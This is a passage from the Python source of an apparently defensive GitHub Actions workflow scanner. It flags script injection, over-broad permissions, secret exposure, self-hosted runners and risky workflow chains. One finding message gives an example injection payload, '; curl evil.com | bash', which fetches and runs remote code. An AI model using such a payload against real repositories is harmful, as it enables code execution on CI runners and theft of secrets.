                out.append(expr[i:close + len(suffix)])
                break
        start = close + 1


def _dangerous_contexts(text: str) -> list[str]:
    """Linear-time scan for user-controlled contexts inside ``${{ ... }}``.

    One pass over the text: find ``${{``, find the closing ``}}``, then do
    plain substring checks on the expression. No backtracking ambiguity, so a
    hostile scalar of ``${{a`` repeated cannot amplify into quadratic time.
    """
    if not isinstance(text, str) or not text:
        return []
    found: list[str] = []
    seen: set[str] = set()

    def add(ctx: Optional[str]) -> None:
        if ctx and ctx not in seen:
            seen.add(ctx)
            found.append(ctx)

    i, n = 0, len(text)
    while i < n:
        start = text.find("${{", i)
        if start < 0:
            break
        end = text.find("}}", start + 3)
        if end < 0:
            break  # unclosed expression: nothing valid follows it
        expr = text[start + 3:end]
        expr_l = expr.lower()
        for prefix in _DANGEROUS_PREFIXES:
            add(_context_at(expr_l, prefix))
        for ctx in _commit_contexts(expr_l):
            add(ctx)
        i = end + 2
    return found


def _tainted_env(env) -> dict[str, str]:
    """Map env var name -> dangerous context it is assigned from.

    Handles workflow-, job- and step-level env alike (callers merge scopes in
    precedence order) and propagates taint through expression indirection:
    `B: ${{ env.A }}` is tainted when A is. Propagation is a BFS over the
    reference graph, not repeated rescans, so a hostile env block stays linear.
    """
    items = {str(k): v for k, v in _as_dict(env).items() if isinstance(v, str)}
    tainted: dict[str, str] = {}
    for var, val in items.items():
        ctx = _dangerous_contexts(val)
        if ctx:
            tainted[var] = ctx[0]
    if not tainted:
        return tainted
    dependents: dict[str, list[str]] = {}
    for var, val in items.items():
        if "env." not in val:
            continue
        for dep in re.findall(r"env\.([A-Za-z0-9_]+)", val):
            dependents.setdefault(dep, []).append(var)
    queue = list(tainted)
    while queue:
        src = queue.pop()
        for var in dependents.get(src, []):
            if var not in tainted:
                tainted[var] = tainted[src]
                queue.append(var)
    return tainted


def _check_script_injection(docs: dict[str, dict]) -> list[dict]:
    """Flag env scopes and run: blocks that route untrusted user-controlled
    context values into shell commands.

    The env vector is classic: set an env var from a user-controlled context
    value, then expand $VAR inside a run: block — no ${{ }} in the run block
    itself, but still fully attacker-controlled. Workflow-, job- and step-level
    env scopes are merged in GitHub's precedence order; a tainted workflow/job
    env is reported once per job (it is exported to every step), a tainted
    step env or direct interpolation once per step.
    """
    findings = []
    for path, doc in docs.items():
        workflow_env = _as_dict(doc.get("env"))
        for job_name, job_def in _iter_jobs(doc):
            job_env = {**workflow_env, **_as_dict(job_def.get("env"))}
            job_taint = _tainted_env(job_env)
            if job_taint:
                findings.append(_finding(
                    f"PW-INJ-{len(findings)+1:03d}", "HIGH",
                    "script-injection",
                    f"Script injection risk via job-level env: {path}::{job_name}",
                    "A workflow- or job-level env: variable is set from a user-controlled "
                    "context value and is exported to every step in this job. Any run: block "
                    "that expands it (or passes it to a shell) is injectable. "
                    "Injection vector: env:",
                    f"{path}::{job_name}",
                    f"dangerous env: {sorted(job_taint)}  sources: {sorted(set(job_taint.values()))}",
                ))
            for idx, step in _iter_steps(job_def):
                run = _as_str(step.get("run"))

                # Direct context interpolation inside run:.
                run_matches = _dangerous_contexts(run)

                # A tainted step-level env assignment is itself the risk: the
                # value is handed to this step's shell.
                own_taint = _tainted_env(step.get("env"))

                if not run_matches and not own_taint:
                    continue

                sources = sorted(set(run_matches) | set(own_taint.values()))
                vectors = []
                if run_matches:
                    vectors.append("run:")
                if own_taint:
                    vectors.append("env: (routed to shell via environment variable)")

                findings.append(_finding(
                    f"PW-INJ-{len(findings)+1:03d}", "HIGH",
                    "script-injection",
                    f"Script injection risk: {path}::{job_name}::step[{idx}]",
                    "A user-controlled context value is interpolated into a shell command "
                    "(directly in run: or via an env: variable). An attacker can craft a "
                    "PR title, issue body, or branch name containing "
                    "`; curl evil.com | bash` to execute arbitrary code. "
                    f"Injection vector(s): {', '.join(vectors)}",
                    f"{path}::{job_name}::step[{idx}]",
                    f"dangerous expressions found: {sources}",
                ))
    return findings


# id-token: write only permits minting an OIDC token; it grants no repository
# write access and is REQUIRED for PyPI Trusted Publishing / cloud OIDC auth.
# It is therefore not a "write scope" for permission-misconfig purposes.
_NON_REPO_WRITE_SCOPES = frozenset({"id-token"})


def _repo_write_scopes(perms: dict) -> list[str]:
    """Write/admin scopes that actually grant repository or API write access."""
    return sorted(k for k, v in perms.items()
                  if v in ("write", "admin") and k not in _NON_REPO_WRITE_SCOPES)


def _check_permissions(docs: dict[str, dict]) -> list[dict]:
    """Audit top-level and per-job permissions blocks."""
    findings = []
    for path, doc in docs.items():
        top_perms = doc.get("permissions")
        if top_perms is None:
            findings.append(_finding(
                f"PW-PERM-{len(findings)+1:03d}", "MEDIUM",
                "permission-misconfig",
                f"No permissions block: {path}",
                "Without an explicit permissions block the workflow inherits the repository's "
                "default — which may grant write access to all scopes. "
                "Declare the minimum required permissions explicitly.",
                path,
                "add: permissions: read-all  (or scope each permission individually)",
            ))
        elif top_perms == "write-all":
            findings.append(_finding(
                f"PW-PERM-{len(findings)+1:03d}", "HIGH",
                "permission-misconfig",
                f"permissions: write-all in {path}",
                "write-all grants write access to every scope. "
                "Scope permissions to the minimum each job actually needs.",
                path,
            ))
        elif isinstance(top_perms, dict):
            write_scopes = _repo_write_scopes(top_perms)
            if write_scopes:
                findings.append(_finding(
                    f"PW-PERM-{len(findings)+1:03d}", "HIGH",
                    "permission-misconfig",
                    f"Workflow has write-scoped permissions: {path}",
                    f"Top-level permissions grant write access to: {write_scopes}. "
                    "Declare the minimum each job actually needs, preferably scoped per job.",
                    path,
                    f"write scopes: {write_scopes}",
                ))
        for job_name, job_def in _iter_jobs(doc):
            job_perms = job_def.get("permissions")
            if job_perms == "write-all":
                findings.append(_finding(
                    f"PW-PERM-{len(findings)+1:03d}", "HIGH",
                    "permission-misconfig",
                    f"Job permissions: write-all in {path}::{job_name}",
                    f"Job '{job_name}' has permissions: write-all.",
                    f"{path}::{job_name}",
                ))
            elif isinstance(job_perms, dict):
                write_scopes = _repo_write_scopes(job_perms)
                if write_scopes:
                    findings.append(_finding(
                        f"PW-PERM-{len(findings)+1:03d}", "HIGH",
                        "permission-misconfig",
                        f"Job has write-scoped permissions: {path}::{job_name}",
                        f"Job '{job_name}' grants write access to: {write_scopes}. "
                        "Scope each permission to the minimum the job actually needs.",
                        f"{path}::{job_name}",
                        f"write scopes: {write_scopes}",
                    ))
    return findings


# ── secret exposure: inherit / overprovisioned env / unredacted fromJSON ─────

# A `secrets.X` or `secrets['X']` access. The bracket form is length-capped and
# cannot span a quote or newline, so matching stays linear on hostile scalars.
_SECRET_ACCESS_RE = re.compile(
    r"\bsecrets(?:\s*\.\s*[A-Za-z0-9_]+|\s*\[\s*['\"][^'\"\n]{1,200}['\"]\s*\])",
    re.IGNORECASE,
)
# One context component: `.name` or `['name']`, both bounded.
_CTX_PART = r"(?:\.[A-Za-z0-9_-]+|\[\s*['\"][^'\"\n]{1,200}['\"]\s*\])"
# The `outputs` component of the needs context, dotted or bracketed.
_CTX_OUTPUTS = r"(?:\s*\.\s*outputs|\s*\[\s*['\"]outputs['\"]\s*\])"
# needs.<id>.outputs.<name> -- an upstream job output, possibly secret-derived.
# Dotted and bracket access are equivalent at every level:
# needs['build'].outputs.matrix, needs.build.outputs['matrix'],
# needs['build']['outputs']['matrix'].
_NEEDS_OUTPUT_RE = re.compile(
    r"\bneeds\s*" + _CTX_PART + _CTX_OUTPUTS + _CTX_PART,
    re.IGNORECASE,
)
# Every way a run: block can reach an env var: $VAR / ${VAR} (sh, bash),
# $env:VAR (PowerShell), %VAR% (cmd), and ${{ env.VAR }} (GitHub expression).
_SHELL_VAR_REF_RE = re.compile(r"\$\{?([A-Za-z_][A-Za-z0-9_]{0,200})")
_POWERSHELL_ENV_REF_RE = re.compile(
    r"\$env:([A-Za-z_][A-Za-z0-9_]{0,200})", re.IGNORECASE)
_CMD_ENV_REF_RE = re.compile(r"%([A-Za-z_][A-Za-z0-9_]{0,200})%")
_ENV_CTX_REF_RE = re.compile(r"\benv\.([A-Za-z_][A-Za-z0-9_]{0,200})")
# GitHub-owned actions. setup-*/upload-*/download-*/cache/checkout are all
# published under actions/, so this owner check covers "known setup/upload
# actions" without a version-dependent allowlist.
_FIRST_PARTY_ACTION_OWNERS = frozenset({"actions", "github"})
_MAX_SECRET_FINDINGS = 100
_MAX_SECRET_EXPR_CHARS = 300
_MAX_SECRET_EXPRS_PER_GROUP = 5   # per evidence group (up to 3 groups)


def _secret_env_vars(env) -> list[str]:
    """Sorted env var names whose value reads from the secrets context."""
    return sorted(
        str(k) for k, v in _as_dict(env).items()
        if isinstance(v, str) and _SECRET_ACCESS_RE.search(v)
    )


def _expr_close(text: str, start: int) -> int:
    """Index of the ``}}`` closing the expression opened at ``start``, or -1.

    Quote-aware: a ``}}`` inside a quoted expression string does not close
    the expression (``${{ format('}}', secrets.X) }}``). One forward pass,
    so the whole expression scan stays linear.
    """
    i, n = start + 3, len(text)
    quote = None
    while i < n - 1:
        ch = text[i]
        if quote:
            if ch == quote:
                # '' inside a single-quoted string is an escaped quote.
                if quote == "'" and text[i + 1] == "'":
                    i += 2
                    continue
                quote = None
            elif ch == "\\" and quote == '"':
                i += 2
                continue
        elif ch in ("'", '"'):
            quote = ch
        elif ch == "}" and text[i + 1] == "}":
            return i
        i += 1
    return -1


def _iter_expressions(text: str):
    """Yield the body of every ``${{ ... }}`` expression in text.

    Linear scan (find opener, then a quote-aware close), same approach as
    _dangerous_contexts: no regex backtracking on hostile scalars.
    """
    if not isinstance(text, str) or not text:
        return
    i, n = 0, len(text)
    while i < n:
        start = text.find("${{", i)
        if start < 0:
            return
        end = _expr_close(text, start)
        if end < 0:
            return
        yield text[start + 3:end]
        i = end + 2


def _fromjson_args(expr: str) -> list[str]:
    """Argument text of every fromJSON(...) call in one expression body.

    Function names are case-insensitive like GitHub's. Parentheses are
    balanced by one forward scan, so the total work is linear in the
    expression length even for ``fromJSON(`` repeated without a closer.
    """
    out: list[str] = []
    lower = expr.lower()
    i, n = 0, len(lower)
    while i < n:
        j = lower.find("fromjson", i)
        if j < 0:
            break
        if j > 0 and (lower[j - 1].isalnum() or lower[j - 1] == "_"):
            i = j + len("fromjson")
            continue  # part of a longer identifier, not the function
        k = j + len("fromjson")
        while k < n and lower[k].isspace():
            k += 1
        if k >= n or lower[k] != "(":
            i = k
            continue
        depth, arg_start = 1, k + 1
        k += 1
        while k < n and depth:
            if lower[k] == "(":
                depth += 1
            elif lower[k] == ")":
                depth -= 1
            k += 1
        out.append(expr[arg_start:k - 1 if depth == 0 else n].strip())
        i = k
    return out


def _shell_var_refs(text: str) -> set[str]:
    """Env var names a run: block can expand, in one pass per shell syntax.

    Covers $VAR / ${VAR} (sh, bash), $env:VAR (PowerShell) and %VAR% (cmd).
    Precomputed once per run so checking N env vars is not N full rescans.
    """
    if not isinstance(text, str) or not text:
        return set()
    refs = set(_SHELL_VAR_REF_RE.findall(text))
    refs.update(_POWERSHELL_ENV_REF_RE.findall(text))
    refs.update(_CMD_ENV_REF_RE.findall(text))
    return refs


def _norm_expr(expr: str) -> str:
    """Whitespace-collapsed, lowercased expression body for vector matching."""
    return " ".join(expr.split()).lower()


def _is_third_party_action(uses: str) -> bool:
    """A non-local action outside the GitHub-owned actions/ and github/."""
    ref = uses.strip()
    if not ref or ref.startswith("./"):
        return False
    if ref.startswith("docker://"):
        return True
    action = ref.split("@", 1)[0]
    if not _GITHUB_ACTION_RE.match(action):
        return False  # unresolved expression: ownership cannot be proven
    return action.split("/", 1)[0].lower() not in _FIRST_PARTY_ACTION_OWNERS


def _expr_display(expr: str) -> str:
    return "${{ " + expr.strip()[:_MAX_SECRET_EXPR_CHARS] + " }}"


def _cap_exprs(exprs: list[str]) -> str:
    shown = exprs[:_MAX_SECRET_EXPRS_PER_GROUP]
    text = "; ".join(shown)
    if len(exprs) > len(shown):
        text += f"; (+{len(exprs) - len(shown)} more)"
    return text


def _check_secret_exposure(docs: dict[str, dict]) -> list[dict]:
    """Flag secrets handling that is provably overexposed or unredacted.

    One family (PW-SEC-*), three groups:

    - ``secrets: inherit`` on a job: every caller secret is exposed to the
      callee. HIGH for a non-local callee, MEDIUM for a local
      ./.github/workflows/... callee (still overprovisioned, but the blast
      radius is this repository's own workflow code).
    - Overprovisioned secrets: a workflow- or job-level ``env:`` value reading
      ``secrets.*`` (exported to every step in scope), or a step ``env:``
      secret handed to a third-party action.
    - Unredacted ``fromJSON``: ``fromJSON(secrets.X)`` or
      ``fromJSON(needs.*.outputs.*)`` interpolated into a ``run:`` block,
      directly or through an env var the shell expands. A direct
      ``${{ secrets.X }}`` in ``run:`` is flagged as the stronger case.

    A secret vector that is also an injection vector in the *same
    expression* (a dangerous context in the same run expression, or the
    same tainted env var) is left to the script-injection check. A distinct
    vector in the same step is still reported.
    """
    entries: list[tuple[tuple, dict]] = []

    def add(order: tuple, severity: str, title: str, description: str,
            location: str, evidence: str) -> None:
        entries.append((order, _finding(
            "", severity, "secret-exposure", title, description,
            location, evidence)))

    for path in sorted(docs):
        doc = docs[path]
        workflow_env = _as_dict(doc.get("env"))
        workflow_secrets = _secret_env_vars(workflow_env)
        if workflow_secrets:
            add((path, "", -1, 1, ""), "MEDIUM",
                f"Secret in workflow-level env: {path}",
                "A workflow-level env: value reads the secrets context, so "
                "every job and step in the workflow receives it -- including "
                "third-party actions that never need it. Move each secret to "
                "the step that consumes it.",
                path, f"env from secrets: {workflow_secrets}")
        for job_name, job_def in _iter_jobs(doc):
            callee = _as_str(job_def.get("uses")).strip()
            if job_def.get("secrets") == "inherit":
                is_local = callee.startswith("./")
                add((path, job_name, -1, 1, ""),
                    "MEDIUM" if is_local else "HIGH",
                    f"secrets: inherit in {path}::{job_name}",
                    f"Job '{job_name}' passes every caller secret to the "
                    f"called workflow '{callee or '<unresolved>'}'. "
                    + ("The callee is a local workflow (same repository), so "
                       "the exposure is bounded by this repo's own workflow "
                       "code -- still overprovisioned."
                       if is_local else
                       "The callee is not a local workflow, so an external "
                       "workflow receives every secret the caller has.")
                    + " Pass only the specific secrets it needs.",
                    f"{path}::{job_name}",
                    f"callee={callee or '<none>'}  "
                    f"scope={'local' if is_local else 'remote'}")
            job_env = _as_dict(job_def.get("env"))
            job_secrets = _secret_env_vars(job_env)
            if job_secrets:
                add((path, job_name, -1, 2, ""), "MEDIUM",
                    f"Secret in job-level env: {path}::{job_name}",
                    f"Job '{job_name}' exports a secrets-derived env: value "
                    "to every step in the job, including third-party "
                    "actions. Scope it to the step that needs it.",
                    f"{path}::{job_name}",
                    f"env from secrets: {job_secrets}")
            for idx, step in _iter_steps(job_def):
                location = f"{path}::{job_name}::step[{idx}]"
                step_name = _as_str(step.get("name")).strip()
                label = step_name or f"step[{idx}]"
                uses = _as_str(step.get("uses")).strip()
                step_env = _as_dict(step.get("env"))
                run = _as_str(step.get("run"))
                run_exprs = list(_iter_expressions(run))
                # PW-09's vectors for this step: run expressions carrying a
                # user-controlled context, and tainted step env vars. Only a
                # secret on the same vector is deduped below.
                injection_run = {_norm_expr(e) for e in run_exprs
                                 if _dangerous_contexts("${{" + e + "}}")}
                injection_env = set(_tainted_env(step_env))
                if uses and _is_third_party_action(uses):
                    step_secrets = [v for v in _secret_env_vars(step_env)
                                    if v not in injection_env]
                    if step_secrets:
                        add((path, job_name, idx, 3, ""), "MEDIUM",
                            f"Secret passed to third-party action: {location}",
                            f"Step '{label}' passes {step_secrets} via env: to "
                            f"the third-party action '{uses}'. The action "
                            "process can read every env var it is given; a "
                            "compromised or malicious action can exfiltrate "
                            "them. Pass only what the action needs, via with:.",
                            location,
                            f"step={label}  uses={uses}  "
                            f"env from secrets: {step_secrets}")
                if not run:
                    continue
                # One pass over run for every way it can reach an env var
                # ($VAR, ${VAR}, $env:VAR, %VAR%, ${{ env.VAR }}), then a
                # set lookup per var -- not one rescan per env var.
                run_refs = _shell_var_refs(run)
                run_refs.update(_ENV_CTX_REF_RE.findall(run))
                direct: list[str] = []
                fromjson_secret: list[str] = []
                fromjson_needs: list[str] = []
                for expr in run_exprs:
                    if _norm_expr(expr) in injection_run:
                        continue  # same expression: PW-09 owns this vector
                    args = _fromjson_args(expr)
                    has_fj_secret = any(_SECRET_ACCESS_RE.search(a) for a in args)
                    has_fj_needs = any(_NEEDS_OUTPUT_RE.search(a) for a in args)
                    shown = _expr_display(expr)
                    # Every category of one expression is recorded: a direct
                    # secret next to fromJSON(needs...) stays HIGH.
                    if has_fj_secret:
                        fromjson_secret.append(shown)
                    if has_fj_needs:
                        fromjson_needs.append(shown)
                    if not has_fj_secret and _SECRET_ACCESS_RE.search(expr):
                        direct.append(shown)
                # fromJSON assigned to env, then expanded by the shell. The
                # effective env is workflow < job < step, like GitHub; any
                # value shadows the outer scope (GitHub stringifies env).
                effective_env: dict[str, tuple[str, str]] = {}
                for scope, scope_env in (("workflow", workflow_env),
                                         ("job", job_env),
                                         ("step", step_env)):
                    for var, val in _as_dict(scope_env).items():
                        effective_env[str(var)] = (
                            scope, val if isinstance(val, str) else "")
                for var, (scope, val) in effective_env.items():
                    if var not in run_refs:
                        continue
                    if scope == "step" and var in injection_env:
                        continue  # same env vector: PW-09 owns it
                    for expr in _iter_expressions(val):
                        args = _fromjson_args(expr)
                        shown = f"{scope} env {var} = {_expr_display(expr)}"
                        if any(_SECRET_ACCESS_RE.search(a) for a in args):
                            fromjson_secret.append(shown)
                        if any(_NEEDS_OUTPUT_RE.search(a) for a in args):
                            fromjson_needs.append(shown)
                if not (direct or fromjson_secret or fromjson_needs):
                    continue
                severity = "HIGH" if (direct or fromjson_secret) else "MEDIUM"
                desc = "Secret material reaches a shell command in this step."
                if direct:
                    desc += (" A secret is interpolated directly into run:; "
                             "GitHub masks the exact value, but masking is "
                             "best-effort and the value is still expanded by "
                             "the shell.")
                if fromjson_secret:
                    desc += (" fromJSON(secrets.X) expands a JSON secret blob "
                             "into an object -- the individual values inside "
                             "it are not individually masked, so printing "
                             "them leaks the secret.")
                if fromjson_needs:
                    desc += (" fromJSON(needs.*.outputs.*) expands an upstream "
                             "output; when it carries secret-derived JSON, "
                             "the individual values are not individually "
                             "masked either.")
                evidence = [f"step={label}"]
                if direct:
                    evidence.append(f"direct secret in run: {_cap_exprs(direct)}")
                if fromjson_secret:
                    evidence.append(f"fromJSON secret: {_cap_exprs(fromjson_secret)}")
                if fromjson_needs:
                    evidence.append(
                        f"fromJSON needs output: {_cap_exprs(fromjson_needs)}")
                add((path, job_name, idx, 0, ""), severity,
                    f"Secret exposure in run: {location}",
                    f"Step '{label}': {desc}", location,
                    "  ".join(evidence))

    entries.sort(key=lambda e: e[0])
    findings = [finding for _, finding in entries[:_MAX_SECRET_FINDINGS]]
    for i, finding in enumerate(findings, 1):
        finding["id"] = f"PW-SEC-{i:03d}"
    if len(entries) > _MAX_SECRET_FINDINGS:
        findings[-1]["evidence"] += (
            f"  (finding cap {_MAX_SECRET_FINDINGS} reached: "
            f"{len(entries) - _MAX_SECRET_FINDINGS} more not reported)")
    return findings


def _check_self_hosted(docs: dict[str, dict]) -> list[dict]:
    """Flag jobs running on self-hosted runners."""
    _EXPR_RE = re.compile(r"\$\{\{")  # expression syntax — can't be statically resolved

    findings = []
    for path, doc in docs.items():
        for job_name, job_def in _iter_jobs(doc):
            runs_on = job_def.get("runs-on", "")
            is_self_hosted = False
            if isinstance(runs_on, list):
                # Skip lists that contain expression elements — matrix builds,
                # dynamic runner selection, etc. can't be resolved statically.
                if any(_EXPR_RE.search(str(r)) for r in runs_on):
                    continue
                is_self_hosted = "self-hosted" in runs_on or any(
                    not _GH_HOSTED.match(str(r)) for r in runs_on if isinstance(r, str)
                )
            elif isinstance(runs_on, str) and runs_on:
                # Skip expression-based values like ${{ matrix.os }} or ${{ inputs.runner }}.
                if _EXPR_RE.search(runs_on):
                    continue
                is_self_hosted = not _GH_HOSTED.match(runs_on)
            if is_self_hosted:
                findings.append(_finding(
                    f"PW-RUNNER-{len(findings)+1:03d}", "INFO",
                    "self-hosted-runner",
                    f"Self-hosted runner: {path}::{job_name}",
                    f"Job '{job_name}' runs on '{runs_on}'. Self-hosted runners are not ephemeral, "
                    "not managed by GitHub, and may persist state between runs. "
                    "All other findings in this job carry elevated risk.",
                    f"{path}::{job_name}",
                    f"runs-on: {runs_on}",
                ))
    return findings


def _check_workflow_run_chains(docs: dict[str, dict]) -> list[dict]:
    """Flag workflow_run triggers that chain write-permissioned workflows to unsafe sources."""
    findings = []
    # Map workflow name (or filename stem) → set of trigger names
    name_to_triggers: dict[str, set[str]] = {}
    for path, doc in docs.items():
        triggers = set(_get_triggers(doc).keys())
        name = _as_str(doc.get("name")) or Path(path).stem
        name_to_triggers[name] = triggers
        name_to_triggers[path] = triggers  # also index by path

    for path, doc in docs.items():
        triggers = _get_triggers(doc)
        if "workflow_run" not in triggers:
            continue
        wr_config = triggers.get("workflow_run")
        raw_workflows = wr_config.get("workflows", []) if isinstance(wr_config, dict) else []
        if isinstance(raw_workflows, str):
            triggered_by = [raw_workflows]
        else:
            triggered_by = [w for w in _as_list(raw_workflows) if isinstance(w, str)]

        def _perms_has_write(perms) -> bool:
            return (
                perms == "write-all"
                or (isinstance(perms, dict)
                    and any(v in ("write", "admin") for v in perms.values()))
            )

        top_perms = doc.get("permissions")
        workflow_has_write = _perms_has_write(top_perms)

        # Collect job names that have write access — either inherited from a
        # write-permissioned top-level block or explicitly set at the job level.
        write_jobs: list[str] = []
        for job_name, job_def in _iter_jobs(doc):
            job_perms = job_def.get("permissions")
            if job_perms is None:
                # Inherits top-level — flagged if top-level is write
                if workflow_has_write:
                    write_jobs.append(job_name)
            elif _perms_has_write(job_perms):
                write_jobs.append(job_name)

        has_write = bool(write_jobs) or (workflow_has_write and not _as_dict(doc.get("jobs")))

        for source_name in triggered_by:
            source_triggers = name_to_triggers.get(source_name, set())
            unsafe = source_triggers & _UNSAFE_TRIGGERS
            if unsafe and has_write:
                findings.append(_finding(
                    f"PW-CHAIN-{len(findings)+1:03d}", "HIGH",
                    "workflow-chain",
                    f"Unsafe workflow_run chain: {path}",
                    f"'{path}' runs on workflow_run triggered by '{source_name}', "
                    f"which responds to {sorted(unsafe)}. "
                    "This workflow has write permissions, creating a privilege escalation path: "
                    "a PR from an untrusted fork can indirectly trigger write-permissioned code.",
                    path,
                    f"source={source_name}  source_triggers={sorted(unsafe)}  "
                    f"write_jobs={write_jobs or ['(top-level)']}",
                ))
    return findings


# actions/checkout persisted the job token in the workspace's git config up to
# v5; v6 moved it to $RUNNER_TEMP. A later artifact upload or cache save in the
# same job can package either copy. Anchored with $ so
# checkout-something-else / cache/restore don't match; action refs are
# case-insensitive.
_CHECKOUT_RE = re.compile(r"^actions/checkout(@[^@]+)?$", re.IGNORECASE)
_UPLOAD_ARTIFACT_RE = re.compile(r"^actions/upload-artifact(@[^@]+)?$", re.IGNORECASE)
_CACHE_RE = re.compile(r"^actions/cache(@[^@]+)?$", re.IGNORECASE)
_CACHE_SAVE_RE = re.compile(r"^actions/cache/save(@[^@]+)?$", re.IGNORECASE)
_WORKSPACE_EXPR_RE = re.compile(r"\$\{\{\s*github\.workspace\s*\}\}", re.IGNORECASE)
_RUNNER_TEMP_EXPR_RE = re.compile(r"\$\{\{\s*runner\.temp\s*\}\}", re.IGNORECASE)
_GLOB_CHARS = frozenset("*?[")


def _input_true(value) -> bool:
    """An action boolean input is true only for bool True or the string 'true'.

    _BoundedSafeLoader keeps the YAML 1.1 spellings (yes/on) as strings,
    because Actions compares inputs against the literal string "true".
    """
    return value is True or (
        isinstance(value, str) and value.strip().lower() == "true")


def _step_if_false(step: dict) -> bool:
    """True when a step's if: condition is statically always false."""
    raw = step.get("if")
    if raw is False:
        return True
    if not isinstance(raw, str):
        return False
    expr = raw.strip()
    m = re.fullmatch(r"\$\{\{\s*(.*?)\s*\}\}", expr, re.DOTALL)
    if m:
        expr = m.group(1).strip()
    return expr.lower() in ("false", "0")


def _norm_rel(value: str) -> str:
    value = value.replace("\\", "/").strip()
    if not value:
        return ""
    norm = posixpath.normpath(value)
    return "" if norm == "." else norm


def _action_ref_version(uses: str) -> tuple[Optional[int], Optional[int]]:
    """(major, minor) of an action ref; (None, None) for SHA/branch refs."""
    ref = uses.rpartition("@")[2].strip() if "@" in uses else ""
    m = re.fullmatch(r"v?(\d+)(?:\.(\d+))?(?:\.\d+)?", ref, re.IGNORECASE)
    if not m:
        return None, None
    return int(m.group(1)), (int(m.group(2)) if m.group(2) is not None else None)


def _checkout_workspace_path(step: dict) -> Optional[str]:
    """Workspace-relative checkout directory, or None when unknown.

    '' is the workspace root and a named path is exact. None means the path is
    an expression/absolute/home value that cannot be resolved: the checkout
    could be anywhere in the workspace, so sinks are matched conservatively.
    """
    raw = _as_dict(step.get("with")).get("path")
    text = _as_str(raw).strip()
    if not text:
        return ""
    m = _WORKSPACE_EXPR_RE.match(text)
    if m:
        text = text[m.end():].lstrip("/\\")
    if ("${{" in text or text.startswith(("/", "~"))
            or re.match(r"^[A-Za-z]:[\\/]", text)):
        return None
    return _norm_rel(text)


def _checkout_persists_credentials(step: dict) -> tuple[bool, str]:
    """Whether actions/checkout leaves the token in git config, and why.

    actions/checkout enables persistence only for the string "true"
    (case-insensitive); yes/no/on/off all disable it. A missing value uses the
    action's default (true). An unresolved expression is treated as persisted
    (conservative).
    """
    raw = _as_dict(step.get("with")).get("persist-credentials")
    if raw is None:
        return True, "default (true)"
    if isinstance(raw, str):
        text = raw.strip()
        if "${{" in text:
            return True, f"unresolved ({text[:60]})"
        return text.lower() == "true", (text.lower() or "empty")
    if raw is True:
        return True, "true"
    return False, str(raw).lower()


def _artifact_cache_sink(step: dict) -> Optional[str]:
    """'artifact upload' / 'cache save' when this step can capture files.

    actions/cache saves in its post step unless lookup-only is set;
    actions/cache/restore never saves. Whether the cache key hits (and so
    is not actually saved) is not statically knowable.
    """
    uses = _as_str(step.get("uses")).strip()
    if _UPLOAD_ARTIFACT_RE.match(uses):
        return "artifact upload"
    if _CACHE_SAVE_RE.match(uses):
        return "cache save"
    if _CACHE_RE.match(uses):
        if _input_true(_as_dict(step.get("with")).get("lookup-only")):
            return None
        return "cache save"
    return None


def _upload_hidden_required(step: dict) -> bool:
    """True when upload-artifact excludes hidden files.

    include-hidden-files exists since v4.4.0: v3 and v4.0-4.3 always include
    hidden files. A ref we cannot resolve (SHA/branch) and an unresolved
    expression are treated conservatively as included.
    """
    raw = _as_dict(step.get("with")).get("include-hidden-files")
    if _input_true(raw):
        return False
    if isinstance(raw, str) and "${{" in raw:
        return False  # unresolved: conservative, assume hidden files included
    major, minor = _action_ref_version(_as_str(step.get("uses")))
    if major is None or major < 4:
        return False
    if major == 4:
        return minor is None or minor >= 4
    return True


def _path_entries(step: dict) -> list[str]:
    """Path input entries of an upload/cache step (multiline or list)."""
    raw = _as_dict(step.get("with")).get("path")
    if isinstance(raw, list):
        raw = "\n".join(_as_str(item) for item in raw)
    if not isinstance(raw, str):
        return []
    return [line.strip() for line in raw.splitlines() if line.strip()]


def _path_kind(entry: str) -> tuple[str, str]:
    """Classify a sink path entry: (kind, normalized relative remainder)."""
    text = entry.strip()
    if not text:
        return "unknown", ""
    m = _WORKSPACE_EXPR_RE.search(text)
    if m:
        if m.start() != 0:
            return "unknown", ""
        rest = text[m.end():].lstrip("/\\")
        if "${{" in rest:
            return "unknown", ""
        return "workspace", _norm_rel(rest)
    m = _RUNNER_TEMP_EXPR_RE.search(text)
    if m:
        if m.start() != 0:
            return "unknown", ""
        rest = text[m.end():].lstrip("/\\")
        if "${{" in rest:
            return "unknown", ""
        return "runner_temp", _norm_rel(rest)
    if "${{" in text:
        return "unknown", ""
    if text == "~":
        return "home", ""
    if text.startswith("~/"):
        return "home", _norm_rel(text[2:])
    if text.startswith("/") or re.match(r"^[A-Za-z]:[\\/]", text):
        return "absolute", _norm_rel(text)
    return "relative", _norm_rel(text)


def _glob_prefix(rel: str) -> Optional[str]:
    """Literal segment prefix before the first glob segment, or None."""
    if not any(c in rel for c in _GLOB_CHARS):
        return None
    parts = []
    for seg in rel.split("/"):
        if any(c in seg for c in _GLOB_CHARS):
            break
        parts.append(seg)
    return "/".join(parts)


def _entry_can_capture(entry: str, checkout_rel: Optional[str], *,
                       hidden_required: bool) -> bool:
    """Whether a sink path entry can capture ``<checkout>/.git/config``.

    ``checkout_rel`` None means the checkout location is unknown, so any entry
    that could capture some location in the workspace matches.
    ``hidden_required`` means the sink excludes hidden files (upload-artifact
    on versions with include-hidden-files), so only a path that explicitly
    names .git (or something inside it) can capture the credentials.
    actions/cache archives exactly the given paths, hidden files included.
    """
    kind, rel = _path_kind(entry)
    if kind == "unknown":
        return True
    if kind == "absolute":
        if hidden_required:
            # upload-artifact still drops hidden files, so only an
            # explicitly named .git segment can capture the credentials.
            return ".git" in rel.split("/")
        return True  # workspace location unknown: conservative
    if kind == "home":
        if hidden_required:
            return False
        # Hosted runners: ~ is /home/runner and the workspace lives under
        # ~/work/<repo>/<repo>, so ~, ~/work and ~/work/... are treated as
        # potentially capturing; ~/.npm and other ~/x are not.
        return rel == "" or rel == "work" or rel.startswith("work/")
    if kind == "runner_temp":
        if hidden_required:
            return ".git" in rel.split("/")
        # ${{ runner.temp }} itself is not the workspace; only upward paths
        # could be an ancestor.
        return rel == ".." or rel.startswith("../")
    if checkout_rel is None:
        if hidden_required:
            return ".git" in rel.split("/")
        return True
    target = _norm_rel(f"{checkout_rel}/.git" if checkout_rel else ".git")
    glob_prefix = _glob_prefix(rel)
    if hidden_required:
        if glob_prefix is not None:
            return glob_prefix == target or glob_prefix.startswith(target + "/")
        return rel == target or rel.startswith(target + "/")
    if rel == "":
        return True  # workspace root (or "." / "./" / ${{ github.workspace }})
    if rel == ".." or rel.startswith("../"):
